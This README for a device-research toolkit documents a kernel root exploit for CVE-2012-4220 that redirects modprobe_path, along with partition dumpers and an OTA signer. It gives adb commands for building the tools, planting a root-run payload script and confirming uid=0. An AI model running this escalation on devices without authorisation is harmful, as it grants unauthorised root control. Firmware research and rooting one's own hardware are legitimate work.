# tools

All sources are ours; they are written to be rebuilt with the Android NDK (C) or rustc (Rust).

| file | what it is |
|---|---|
| `diagexp2.c` | **the root exploit**: CVE-2012-4220 arbitrary 2-byte write → `modprobe_path` → root script |
| `trigger.c` | execs a 4-byte `ff ff ff ff` file, which makes the kernel run `modprobe_path` (our script) |
| `restorem.c` | restores `modprobe_path` to `/sbin/modprobe` (only safe in a boot where the diag id is low) |
| `dump.rs` | static ARMv7 musl dumper: every readable MTD partition to `/sdcard/startim-dump/` |
| `dump.c` | earlier libc version of the dumper (kept for reference; use `dump.rs`) |
| `sign23.py` | correct Android 2.3 whole-file OTA signer (raw 256-byte RSA, 6-byte footer); key was not trusted |
| `build.sh` | builds the two C tools with NDK r27 and the Rust dumper with rustc |

## Build and use

```sh
./build.sh
adb push diagexp2 trigger /data/local/tmp/
adb shell chmod 755 /data/local/tmp/diagexp2 /data/local/tmp/trigger
# payload the kernel will run as root (edit freely):
adb shell 'printf "#!/system/bin/sh\n/system/bin/id > /data/local/tmp/root-id.txt\n" > /data/local/tmp/r'
adb shell chmod 755 /data/local/tmp/r
adb shell /data/local/tmp/diagexp2        # overwrites modprobe_path, runs /data/local/tmp/r
adb shell cat /data/local/tmp/root-id.txt # uid=0(root) gid=0(root)
```

`diagexp2` rewrites `/data/local/tmp/r` itself with a fixed payload (`id` + `/proc/version`); replace that
content if you need something else, or write your own script and use `trigger` (the `modprobe_path` stays
pointing at `/data/local/tmp/r` until reboot).

## Caveats

* One exploit run per boot (the diag counter saturates at 0xffff).
* `modprobe_path` is kernel data and comes back as `/sbin/modprobe` on reboot.
* The payload script runs with `PATH=/sbin:/usr/sbin:/bin:/usr/bin`, cwd `/`, so use absolute paths.
* The kernel's `request_module` path is triggered by an unknown binary format; any `execve` of such a file works.
